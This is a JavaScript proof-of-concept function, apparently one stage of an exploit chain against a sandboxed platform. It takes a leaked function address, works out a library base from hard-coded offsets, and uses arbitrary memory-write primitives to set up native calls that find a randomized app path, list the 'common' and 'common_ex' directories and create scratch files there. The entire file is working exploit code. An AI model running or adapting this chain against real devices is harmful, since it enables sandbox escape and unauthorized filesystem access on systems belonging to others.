// List the app dir's common/ subdir and try creating a scratch file there.
function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };
  const pbuf = malloc(0x100); for (let i = 0; i < 0x100; i++) write8(pbuf + i, 0);
  const plen = malloc(8); write64(plen, 0x100);
  const dbuf = malloc(0x1000), dbuf2 = malloc(0x1000);

  const rndpath = S(0x1c200), open = S(0x1bed0), openat = S(0x1b390), getdents = S(0x1d550);
  const windows = (tag, addr) => {
    const out = [];
    for (let i = 0; i < 8; i++) out.push({ tag: tag + '_' + i, addr: addr + i * 64, length: 64 });
    return out;
  };
  globalThis.PROBE_OUTPUTS = [
    { tag: 'path', addr: pbuf, length: 64 },
    ...windows('common', dbuf),
    ...windows('common_ex', dbuf2),
  ];

  return [
    { address: rndpath, args: [0, pbuf, plen], tag: 'randomized_path' },
    { address: open, args: [pbuf, 0, 0], tag: 'open_appdir' },
    { address: openat, args: [5, str('common'), 0, 0], tag: 'oa_common' },
    { address: getdents, args: [8, dbuf, 0x1000], tag: 'getdents_common' },
    { address: openat, args: [5, str('common_ex'), 0, 0], tag: 'oa_common_ex' },
    { address: getdents, args: [9, dbuf2, 0x1000], tag: 'getdents_common_ex' },
    { address: openat, args: [8, str('glbrk57.bin'), 0x602, 0x180], tag: 'create_in_common' },
    { address: openat, args: [5, str('common/glbrk57b.bin'), 0x602, 0x180], tag: 'create_common_path' },
  ];
}
